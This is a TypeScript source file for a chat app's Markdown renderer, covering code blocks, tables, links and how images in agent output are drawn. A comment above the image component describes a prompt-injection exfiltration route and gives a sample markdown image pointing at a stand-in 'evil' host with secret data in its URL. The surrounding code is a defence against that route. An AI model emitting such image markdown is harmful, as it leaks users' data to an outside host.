/** The chat-variant vocabulary of the shared Markdown renderer. */
import React from "react";
import { defaultUrlTransform } from "react-markdown";
import { Image as ImageIcon } from "lucide-react";

import { cn } from "../../lib/cn";
import { handleExternalLinkClick } from "../../lib/externalLinks";
import { ChatCodeBlock } from "../../remote/chat/messages/ChatCodeBlock";
import { ZoomableImage } from "../../remote/chat/messages/imageLightbox";
import { MarkdownLink, parseFileLinkHref } from "../../remote/chat/messages/markdownLinks";
import { MarkdownTable } from "../../remote/chat/messages/markdownTable";
import { MermaidCodeBlock } from "../../remote/chat/messages/mermaidBlock";
import { TaskCheckbox, TaskListItem } from "./taskList";

/** Only an image the page already holds (data:/blob:) is drawn inline; nothing is fetched for it. */
const INLINE_MARKDOWN_IMAGE = /^(?:data:image\/|blob:)/i;

/**
 * react-markdown strips data:/blob: sources and colon-containing file hrefs (`README.md:42`,
 * `C:\repo\a.ts`, `file:///...`) by default; allow inline images for `src` and valid workspace
 * file links for `href` (which `MarkdownLink` always renders as buttons, never `<a href>`),
 * while leaving every other URL on the library's own safe list.
 */
export function chatMarkdownUrlTransform(url: string, key: string): string {
  if (key === "src" && INLINE_MARKDOWN_IMAGE.test(url)) return url;
  if (key === "href" && parseFileLinkHref(url) !== null) return url;
  return defaultUrlTransform(url);
}

/**
 * Markdown image from agent output. A remote `src` would be fetched the moment it renders, which
 * lets injected text exfiltrate data through the URL (`![](https://evil/?d=secret)`). A remote
 * image is therefore drawn as a link showing its alt text and host that the reader taps to open.
 */
/** Set by markdown `a` overrides: an image inside a link must not render a second, nested anchor. */
export const MarkdownLinkContext = React.createContext(false);

export const ChatMarkdownImage: React.FC<{ src?: string; alt?: string }> = ({ src, alt }) => {
  const insideLink = React.useContext(MarkdownLinkContext);
  if (typeof src === "string" && INLINE_MARKDOWN_IMAGE.test(src)) {
    // The page already carries these bytes, so the thumbnail opens the lightbox.
    if (insideLink) {
      return <img src={src} alt={alt ?? ""} loading="lazy" className="my-1 max-w-full rounded-md" />;
    }
    return <ZoomableImage src={src} alt={alt} thumbnailTestId="markdown-inline-image" />;
  }
  let host = "";
  let href: string | undefined;
  if (typeof src === "string" && src.length > 0) {
    try {
      const url = new URL(src);
      if (url.protocol === "http:" || url.protocol === "https:") {
        host = url.host;
        href = src;
      }
    } catch {
      // not an absolute URL: shown as text only, never fetched or linked
    }
  }
  const label = (alt && alt.trim().length > 0 ? alt.trim() : "Image") + (host ? " (" + host + ")" : "");
  const className =
    "inline-flex items-center gap-1 rounded border border-chat-border bg-chat-surface px-1.5 py-0.5 text-xs text-chat-foreground-secondary";
  const icon = <ImageIcon aria-hidden="true" className="size-3 shrink-0" />;
  return href && !insideLink ? (
    <a
      data-testid="markdown-remote-image"
      href={href}
      target="_blank"
      onClick={handleExternalLinkClick}
      rel="noopener noreferrer"
      className={cn(className, "underline underline-offset-2 hover:text-chat-foreground")}
    >
      {icon}
      <span>{label}</span>
    </a>
  ) : (
    <span data-testid="markdown-remote-image" className={className}>
      {icon}
      <span>{label}</span>
    </span>
  );
};

interface CodeBlockProps {
  inline?: boolean;
  className?: string;
  children?: React.ReactNode;
}

const InlineCode: React.FC<CodeBlockProps> = ({ className, children, ...props }) => {
  return (
    <code
      className={cn(
        "bg-chat-surface-raised border border-chat-border/40 text-chat-code px-1.5 py-0.5 rounded-md font-mono text-[0.875em]",
        className
      )}
      {...props}
    >
      {children}
    </code>
  );
};

/** The fence language as written, so `c++`, `c#`, `objective-c`, `f#` survive the chip. */
const CODE_FENCE_LANGUAGE_PATTERN = /(?:^|\s)language-([^\s]+)/;

const CodeBlock: React.FC<CodeBlockProps> = ({ className, children, ...props }) => {
  const match = CODE_FENCE_LANGUAGE_PATTERN.exec(className || "");
  const language = match ? match[1] : "";
  const codeText = String(children).replace(/\n$/, "");
  if (language === "mermaid") {
    // The plain block is the fallback: a diagram that fails, or a reader who asks for the
    // source, still gets the copy and wrap controls every other code block has.
    return (
      <MermaidCodeBlock
        code={codeText}
        fallback={<ChatCodeBlock codeText={codeText} language={language} className={className} {...props} />}
      />
    );
  }
  return <ChatCodeBlock codeText={codeText} language={language} className={className} {...props} />;
};

/**
 * The one chat prose vocabulary, shared by the plain assistant body and rich turns so code
 * blocks (copy, wrap), inline code (0.875em) and blockquotes look the same on both paths. It is
 * hoisted because a map built inside the component hands ReactMarkdown a NEW component identity on every render, which remounts the rendered prose
 * (selection lost, code-block copy state reset) on every poll.
 */
export const CHAT_MARKDOWN_COMPONENTS = {
  code: ({ node, inline, className, children, ...props }: any) => {
    const contentStr = String(children);
    const hasLang = Boolean(className && (className.startsWith("language-") || /language-(\w+)/.test(className)));
    const hasNewline = contentStr.includes("\n");
    const isFenced = hasLang || inline === false || (inline === undefined && hasNewline);
    const isPureInline = !hasLang && !hasNewline && (inline === true || inline === undefined);

    if (isPureInline && !isFenced) {
      return (
        <InlineCode className={className} {...props}>
          {children}
        </InlineCode>
      );
    }
    return (
      <CodeBlock className={className} {...props}>
        {children}
      </CodeBlock>
    );
  },
  pre: ({ children }: any) => <>{children}</>,
  p: ({ children }: any) => {
    const childArray = React.Children.toArray(children);
    const hasBlockChild = childArray.some(
      (child) =>
        React.isValidElement(child) &&
        (child.type === CodeBlock ||
          (typeof child.type === "string" && ["div", "pre", "blockquote", "ul", "ol", "table"].includes(child.type)))
    );
    if (hasBlockChild) {
      return <div className="mb-2.5 last:mb-0">{children}</div>;
    }
    return <p className="mb-2.5 last:mb-0">{children}</p>;
  },
  ul: ({ children }: any) => <ul className="list-disc pl-4 mb-2.5 space-y-1.5">{children}</ul>,
  ol: ({ children }: any) => <ol className="list-decimal pl-4 mb-2.5 space-y-1.5">{children}</ol>,
  h1: ({ children }: any) => (
    <h1 className="mt-4 mb-2 text-xl font-semibold tracking-tight first:mt-0">{children}</h1>
  ),
  h2: ({ children }: any) => (
    <h2 className="mt-3.5 mb-2 text-lg font-semibold tracking-tight first:mt-0">{children}</h2>
  ),
  h3: ({ children }: any) => (
    <h3 className="mt-3 mb-1.5 text-base font-semibold tracking-tight first:mt-0">{children}</h3>
  ),
  h4: ({ children }: any) => (
    <h4 className="mt-1 mb-2 text-sm font-semibold tracking-tight first:mt-0">{children}</h4>
  ),
  h5: ({ children }: any) => (
    <h5 className="mt-1 mb-2 text-sm font-semibold first:mt-0">{children}</h5>
  ),
  h6: ({ children }: any) => (
    <h6 className="mt-1 mb-2 text-xs font-semibold uppercase tracking-wide text-chat-foreground-secondary first:mt-0">
      {children}
    </h6>
  ),
  hr: () => <hr className="my-4 border-0 border-t border-chat-border" />,
  table: ({ children }: any) => <MarkdownTable>{children}</MarkdownTable>,
  thead: ({ children }: any) => <thead>{children}</thead>,
  tbody: ({ children }: any) => <tbody>{children}</tbody>,
  tr: ({ children }: any) => <tr>{children}</tr>,
  th: ({ children }: any) => (
    <th className="border-b border-chat-border px-0 py-2 pr-6 text-left text-xs font-medium text-chat-foreground-secondary">
      {children}
    </th>
  ),
  td: ({ children }: any) => (
    <td className="border-b border-chat-border px-0 py-2 pr-6 align-top text-chat-foreground">
      {children}
    </td>
  ),
  a: ({ href, children }: any) => (
    // File links become buttons (never an <a href> to a local path); external
    // links route through the pane's onOpenExternal when it provides one.
    <MarkdownLink href={href}>
      <MarkdownLinkContext.Provider value={true}>{children}</MarkdownLinkContext.Provider>
    </MarkdownLink>
  ),
  blockquote: ({ children }: any) => (
    <blockquote className="my-2 rounded-lg bg-chat-surface px-3 py-2 text-chat-foreground-secondary">
      {children}
    </blockquote>
  ),
  img: ChatMarkdownImage,
  input: ({ checked }: any) => <TaskCheckbox checked={checked} />,
  li: ({ className, children }: any) => <TaskListItem className={className}>{children}</TaskListItem>,
};
